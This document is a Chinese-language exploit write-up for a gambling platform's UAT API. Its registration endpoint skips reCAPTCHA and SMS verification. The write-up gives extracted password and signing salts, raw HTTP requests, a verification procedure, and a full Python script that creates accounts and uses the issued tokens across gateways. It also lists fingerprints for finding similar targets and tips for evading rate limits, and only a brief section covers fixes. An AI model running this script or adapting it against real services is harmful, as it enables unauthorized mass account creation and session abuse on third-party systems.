# pocketcoins 系博彩网关：uat 环境 /api/center/nootp/register 免 reCAPTCHA / 免短信码建号

## 结论一句话
多环境 API 网关里，**非生产（uat）实例的「免 OTP 注册」分支没有落 reCAPTCHA / 风控校验**。
只要按前端算法自算 `sign`，body 里把 `recaptchaResponse` 传空串（或干脆不带）、不带任何短信码/codeReference，
就能为任意未占用号码建号并当场拿到 `token / secretKey / userId`；该 token+secretKey 还能通过同环境
`<env>-bet-api` 业务网关的签名头校验调用用户级接口 —— 即会话真的可用，不是空跑成功。
生产同名端点 2026-11-12 实测被出口级 `result:113` 一小时硬限流统一拦截，生产是否同样免 OTP 未判定；
uat 用户库与生产隔离，不构成生产风控旁路。

## 端点与信封
- 基址：`https://<env>-casino-api.<vendor>.co`（本例 uat，AWS ELB 直连，无 CDN）
- 业务网关：`https://<env>-bet-api.<vendor>.co`
- 统一 JSON 信封：`{"result":<int>,"info":<string|null>,"data":<obj>,"success":<bool>}`
- 相关路由：
  - `POST /api/center/nootp/register`  免 OTP 注册（本文主角）
  - `POST /api/center/login`           账号密码登录
  - `POST /api/center/checkUsername`   号码注册状态：1006 已注册 / 1005 未注册
  - `GET  /api/center/user/betToken`   用户级接口（需签名头）
  - `GET  /api/bet/order/record/openBetsNum?country=ke`  业务网关用户级接口（bet-api）

## 前置：三样从 bundle 里取的东西
1. 路由前缀（`/api/center/nootp/register` 是否还挂 `/api/center`）
2. password 内层加盐常量
3. sign 的字段拼接顺序 + 月粒度盐

2026-11 实测值（仅供对照，换构建必须重取）：
- `password` 提交值 = `md5(明文口令 + "E6AgEAAkEAno2nAMc3b")`
- `sign` = `md5(account + password + gaid + device.udid + "ceaaceggbbbb")`（末段月粒度盐）
- 另一次记录写作 `md5(account+password+gaid+udid+channel)`，channel 常量即 KSWVVSYS，以 bundle 现取为准

## 建号请求（recaptchaResponse 空串、不带短信码）
```http
POST /api/center/nootp/register HTTP/1.1
Host: <env>-casino-api.<vendor>.co
Content-Type: application/json

{
  "account": "254711122299",
  "password": "<md5(明文+E6AgEAAkEAno2nAMc3b)>",
  "platform": 3,
  "clientTag": 0,
  "country": "ke",
  "channel": "KSWVVSYS",
  "channelCode": "",
  "device": {"udid": "<md5随机>", "lobbyVersion": "1.0.0", "osVersion": "13.0"},
  "invitation_code": "",
  "recaptchaResponse": "",
  "gaid": "<uuid>",
  "sign": "<md5(account+password+gaid+udid+ceaaceggbbbb)>"
}
```

成功回显（实测形态，凭据已脱敏）：
```json
{"result":1,"info":null,"success":true,
 "data":{"token":"<REDACTED>","secretKey":"<REDACTED>","time":<ms>,"userId":<num>,
         "accountType":1,"country":"ke","channel":"KSWVVSYS","bindPhone":true}}
```

## 四步判据（必须全过才算成立）
1. **建号**：`result:1` + `data.token`(32hex) + `data.secretKey`(8 字符) + `data.userId`(数字)。
2. **落库**：同 account + 同 password 打 `POST /api/center/login`
   （body: `account / device{udid} / password / platform / channel`）→ `result:1` 再发一套 token。
3. **凭据可用**：`GET /api/center/user/betToken` 带签名头
   `token: <token>` / `time: <毫秒>` / `r: md5(token + secretKey + time + md5(body))` → `result:1` 且 data 有值。
4. **跨网关可用**：`GET <env>-bet-api.<vendor>.co/api/bet/order/record/openBetsNum?country=ke`
   头 `token: <token>`、`time: <epoch_ms>`、`r: md5(token + secretKey + time + "country=ke" + md5(""))`
   → `{"result":1,"info":"success","success":true}`。注意 r 里拼的是原始 query 串，空 body 用 `md5("")`。
   这一档是本题的增量证据：免 OTP 建出来的会话在业务侧也认。

## 反向对照（判定环境边界，必做）
| 动作 | uat 结果 | 生产结果 |
|---|---|---|
| `POST /api/center/nootp/register` 同一 body | `result:1` 建号发 token | 2026-11-12 为 `{"result":113,"info":"Too many requests, please try again one hour later."}`（出口级一小时限流，无法判定）；更早一轮为 `{"result":100,"info":"Sorry,something went wrong..."}` |
| 生产缺参基线 | — | `{"result":103,"info":"Invalid operation 103."}`（证明端点真实路由，不是被拦死/404） |
| `POST /api/center/checkUsername` 该号 | `1006` 已注册 | `1005` Phone number not registered |
| `POST /api/center/login` 该号同口令 | `result:1` | `1005` |
| uat token 打生产 bet-api | — | `1007 illegal token` |

边界结论：**uat 用户库与生产完全隔离**，该缺陷价值 = 在 uat 上零成本批量开测试号 / 拿可被业务网关使用的会话 /
压测风控与业务链，不能升级为生产账号。遇到生产 `113` 时不要判成「已修复」，那是出口 IP 被一小时限流。

## 复用指纹（找同类目标时先看这几条）
- 子域命名：`uat-` / `dev-` / `cert-` / `staging-` + `casino-api` 同族，与生产 `casino-api` 共用路径与信封，且常配一个同族 `bet-api`。
- 前端 bundle 里同时存在 `nootp/register` 与 `recaptchaResponse`/`h5Response` 字段 → 前端传、后端不一定校验。
- 直接拿一套自算 sign 的 body 打 uat：出现 `result:1` 而生产 `result:100`/`113`，即为该校验缺失。
- 签名算法两套：用户中心 `r=md5(token+secretKey+time+md5(body))`；业务网关带 query 时 `r=md5(token+secretKey+time+query+md5(body))`。

## 失败排查
- uat 也回 `result:100`：sign 拼接错 / 盐过期（按月换）/ password 漏了内层加盐。
- `1006`：号码已注册，换号。
- 返回 HTML 或 4xx：走了系统代理或落到 CDN 边缘，改直连（`--noproxy '*'`、`trust_env=False`）。
- `result:113`：出口级一小时限流（生产常见），换出口或改在 uat 同族域验证逻辑。
- `1005`：打到了生产域（预期，生产不认 uat 账号）。
- 签名头 `r` 不过：`time` 与 `r` 必须同一次请求现算，`md5(body)` 对原始字节算，带 query 的接口拼完整 query。

## Python 复现脚本
```python
#!/usr/bin/env python3
# python3 pocketcoins_uat_nootp_register.py --base https://uat-casino-api.example.co --acct 254711122233 --pw 'Passw0rd!2026'
import argparse, hashlib, json, os, time, uuid, urllib.request

PW_SALT = "E6AgEAAkEAno2nAMc3b"   # 内层：md5(明文 + 该盐)
SIGN_SALT = "ceaaceggbbbb"        # 月粒度盐，2026-11

def md5(s):
    if isinstance(s, str):
        s = s.encode()
    return hashlib.md5(s).hexdigest()

def post(url, obj, headers=None, timeout=15):
    data = json.dumps(obj, separators=(",", ":")).encode()
    h = {"Content-Type": "application/json", "User-Agent": "okhttp/4.9.0"}
    h.update(headers or {})
    req = urllib.request.Request(url, data=data, headers=h, method="POST")
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 直连
    try:
        with opener.open(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

def signed_get(url, token, secret, query="", body=b""):
    ts = str(int(time.time() * 1000))
    payload = token + secret + ts + (query if query else "") + md5(body)
    r = md5(payload)
    h = {"token": token, "time": ts, "r": r, "Content-Type": "application/json"}
    req = urllib.request.Request(url, headers=h, method="GET")
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        with opener.open(req, timeout=15) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="https://<env>-casino-api.<vendor>.co")
    ap.add_argument("--bet", default=None, help="https://<env>-bet-api.<vendor>.co")
    ap.add_argument("--acct", required=True, help="国际格式号码，如 2547XXXXXXXX")
    ap.add_argument("--pw", required=True, help="明文口令")
    ap.add_argument("--country", default="ke")
    ap.add_argument("--channel", default="KSWVVSYS")
    ap.add_argument("--udid", default=None)
    a = ap.parse_args()

    pw = md5(a.pw + PW_SALT)
    udid = a.udid or md5(os.urandom(16))
    gaid = str(uuid.uuid4())
    sign = md5(a.acct + pw + gaid + udid + SIGN_SALT)

    body = {"account": a.acct, "password": pw, "platform": 3, "clientTag": 0,
            "country": a.country, "channel": a.channel, "channelCode": "",
            "device": {"udid": udid, "lobbyVersion": "1.0.0", "osVersion": "13.0"},
            "invitation_code": "", "recaptchaResponse": "", "gaid": gaid, "sign": sign}
    # 注意：recaptchaResponse 为空、无任何短信码 / codeReference

    st, txt = post(a.base + "/api/center/nootp/register", body)
    print("[register]", st, txt[:400])
    j = json.loads(txt) if txt.strip().startswith("{") else {}
    if j.get("result") != 1:
        print("[-] 建号失败：sign/盐/内层 password 加盐有误，或号码已注册(1006)，或打到了生产(100/113)")
        return
    token, secret = j["data"]["token"], j["data"]["secretKey"]
    print("[+] userId =", j["data"].get("userId"))

    st, txt = post(a.base + "/api/center/login",
                   {"account": a.acct, "device": {"udid": udid},
                    "password": pw, "platform": 3, "channel": a.channel})
    print("[login]", st, txt[:300])

    st, txt = signed_get(a.base + "/api/center/user/betToken", token, secret)
    print("[betToken]", st, txt[:200])

    if a.bet:
        q = "country=" + a.country
        st, txt = signed_get(a.bet + "/api/bet/order/record/openBetsNum?" + q, token, secret, q, b"")
        print("[bet-api openBetsNum]", st, txt[:200])

if __name__ == "__main__":
    main()
```

## 修复视角（判断「是不是真修了」）
- 网关层对 `nootp/register` 统一要求 `recaptchaResponse` 并做服务端校验（返回 result 非 1 即拦截）。
- 环境配置基线：uat/dev 与生产用同一份校验中间件下发，避免「只在生产挂」。
- 前端不做的校验不能算校验：`sign` 只是完整性校验，不含人机证明。
- 生产侧看到 `113` 一律视为限流未判定，不算修复证据。